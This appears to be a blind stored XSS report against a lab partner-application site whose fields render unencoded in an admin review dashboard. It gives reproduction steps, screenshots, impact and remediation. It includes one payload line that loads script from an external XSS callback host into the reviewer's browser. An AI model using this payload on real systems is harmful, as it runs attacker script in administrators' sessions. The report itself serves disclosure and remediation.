## Title
Blind Stored XSS in PartnerHub Application Review

## Description
**Affected URL:** https://partnerhub.pwnedbox.site/

The PartnerHub application form stores user-supplied company, contact, and partnership information. According to the reported test, these values are rendered without adequate output encoding in the administrative review interface, allowing JavaScript to execute in the reviewer's browser. The reported external callback indicates a Blind Stored XSS vulnerability.

## Steps to Reproduce

1. Navigate to https://partnerhub.pwnedbox.site/apply.php.
2. Enter an authorized, non-data-collecting XSS test payload into the relevant application fields.
3. Complete the required information and submit the application.
4. Review the application confirmation page.
5. Sign in using the authorized lab administrator account.
6. Open the submitted application and inspect the rendered values.
7. Verify the proof of script execution in the administrative context.

**Payload Used:**

```html
'"><script src=https://xss.report/c/yash0801></script>
```

## POC (Proof of Concept)

**Screenshot 1: Test Input in Company and Contact Information Fields**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/5cb4a831-d105-46d5-9321-d62fec2fd732" />
<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/d3a115a8-bc3f-4969-a8ad-3e14fe5975ff" />

**Screenshot 2: Successful Partner Application Submission**

<img width="959" height="502" alt="image" src="https://github.com/user-attachments/assets/4e8a108f-9887-4e49-a563-470d7fcade2b" />

**Screenshot 3: Administrative Authentication Interface**

<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/ac8a7cd5-e374-4998-96ae-ccd54055db13" />

**Screenshot 4: Stored Application Content in the Review Dashboard**

<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/53875b8a-ff30-4aaa-b3cc-2d5267a7bd2b" />

**Screenshot 5: Execution Confirmation Associated with the Administrative Page**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/4f996308-870f-4aeb-a3fe-675597a2ca4c" />

**Screenshot 6: Callback Evidence Confirming the Affected Browser Context**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/aeb5ef17-eb7c-4b80-bff9-75c2b3a34da8" />
<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/5235d91d-05ad-48b4-864b-500c8a2f8a2f" />

## Impact

- Information accessible to scripts in the administrative page may be exposed.
- Injected JavaScript may execute within an authenticated administrator's browser context.
- Unauthorized operations may be possible depending on the administrator's permissions and existing security controls.

## Remediation

- Apply context-aware output encoding to all user-controlled values. For PHP HTML text and quoted attributes, use `htmlspecialchars()` with appropriate flags and UTF-8 encoding.
- Treat application fields as plain text and validate their expected formats. Where HTML is necessary, use an allowlist-based HTML sanitizer.
- Prevent executable markup and unsafe event handlers through safe rendering practices rather than blacklisting JavaScript function names.
- Deploy a restrictive Content Security Policy and consider WAF protections as additional defensive layers, not replacements for secure output handling.
